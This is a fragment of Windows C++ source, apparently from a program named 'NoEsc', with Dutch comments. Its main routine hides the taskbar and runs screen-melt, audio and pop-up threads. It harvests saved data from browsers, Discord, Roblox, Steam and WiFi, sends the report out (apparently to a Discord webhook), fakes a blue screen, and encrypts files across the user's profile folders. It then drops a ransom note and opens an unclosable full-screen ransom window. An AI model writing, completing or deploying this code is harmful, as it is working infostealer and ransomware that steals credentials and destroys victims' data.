            (LONG_PTR)SetWindowLongPtrW(g_edit,GWLP_WNDPROC,(LONG_PTR)EditProc));

        HWND b=CreateWindowW(L"BUTTON",L"UNLOCK",
            WS_CHILD|WS_VISIBLE|BS_PUSHBUTTON,W/2-100,H/2+90,200,46,h,
            (HMENU)1,NULL,NULL);
        SendMessageW(b,WM_SETFONT,(WPARAM)mid,TRUE);
        SetFocus(g_edit);
        return 0;
    }
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLOREDIT:{
        HDC dc=(HDC)w;
        SetBkMode(dc,TRANSPARENT);
        SetTextColor(dc,RGB(0,255,120));
        static HBRUSH bg=CreateSolidBrush(RGB(8,8,12));
        SetBkColor(dc,RGB(8,8,12));
        return (LRESULT)bg;
    }
    case WM_ERASEBKGND:{
        HDC dc=(HDC)w;
        RECT r; GetClientRect(h,&r);
        HBRUSH b=CreateSolidBrush(RGB(8,8,12));
        FillRect(dc,&r,b); DeleteObject(b);
        return 1;
    }
    case WM_COMMAND:
        if(LOWORD(w)==1) TryUnlock();
        return 0;
    case WM_CLOSE:
        return 0;
    }
    return DefWindowProcW(h,m,w,l);
}

// ------------------------------------------------------------
//  entry
// ------------------------------------------------------------
static void GenKey(){
    BYTE raw[16]; Rb(raw,16);
    char hex[33];
    for(int i=0;i<16;i++) sprintf(hex+i*2,"%02x",raw[i]);
    hex[32]=0;
    g_keyHex=hex;
    BYTE h[32];
    Sha256((BYTE*)hex,32,h);
    memcpy(g_key,h,32);
}

int WINAPI wWinMain(HINSTANCE hi, HINSTANCE, LPWSTR, int){
    SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);

    HANDLE mu=CreateMutexW(NULL,TRUE,L"Global\\NoEscTroll");
    if(GetLastError()==ERROR_ALREADY_EXISTS) return 0;

    srand((unsigned)GetTickCount64());
    GenKey();

    g_taskbar=FindWindowW(L"Shell_TrayWnd",NULL);
    if(g_taskbar) ShowWindow(g_taskbar,SW_HIDE);

    // fase 1: melt + audio + popups
    HANDLE th=CreateThread(NULL,0,MeltThread,NULL,0,NULL);
    CreateThread(NULL,0,AudioThread,NULL,0,NULL);
    CreateThread(NULL,0,PopThread,NULL,0,NULL);

    // fase 2: harvest + exfil (draait naast de melt)
    g_report+="=== NoEsc ===\nKEY: "+g_keyHex+"\n\n";
    DoBrowsers();
    DoDiscord();
    DoRoblox();
    DoFirefox();
    DoSteam();
    DoWiFi();

    if(g_report.size()>100)
        Exfil(g_report);
    else
        Post("=== NoEsc ===\nKEY: "+g_keyHex+"\n(harvest leeg)");

    // wacht tot melt klaar is
    while(!g_meltStop) Sleep(120);
    WaitForSingleObject(th,5000);

    // fase 3: bsod + encrypt
    Bsod(4500);
    Progress(L"Encrypting...");
    wchar_t up[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PROFILE,0,0,up);
    wstring base(up);
    const int ids[]={CSIDL_DESKTOP,CSIDL_MYDOCUMENTS,CSIDL_MYPICTURES,
                     CSIDL_MYMUSIC,CSIDL_MYVIDEO};
    EncWalk(base);
    for(int id: ids){
        wchar_t d[MAX_PATH]={0};
        if(SUCCEEDED(SHGetFolderPathW(NULL,id,0,0,d))) EncWalk(d);
    }

    wstring note=base+L"\\Desktop\\READ_ME_NoEsc.txt";
    string body="YOUR FILES HAS BEEN ENCRYPTED\r\n\r\nkey: "+g_keyHex+
        "\r\nfiles: "+to_string(g_count)+
        "\r\n\r\nDe key staat ook in de discord webhook.\r\n";
    WriteAll(note,(BYTE*)body.data(),(DWORD)body.size());

    // fase 4: ransom
    WNDCLASSEXW wc{sizeof(wc)};
    wc.lpfnWndProc=RansomProc;
    wc.hInstance=hi;
    wc.hCursor=LoadCursor(NULL,IDC_ARROW);
    wc.lpszClassName=L"NoEscRansom";
    RegisterClassExW(&wc);

    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HWND hw=CreateWindowExW(WS_EX_TOPMOST,wc.lpszClassName,L"NoEscape",
        WS_POPUP|WS_VISIBLE,0,0,W,H,NULL,NULL,hi,NULL);
    ShowWindow(hw,SW_SHOW);

    MSG msg;
    while(GetMessageW(&msg,NULL,0,0)){ TranslateMessage(&msg); DispatchMessageW(&msg); }
    return 0;
}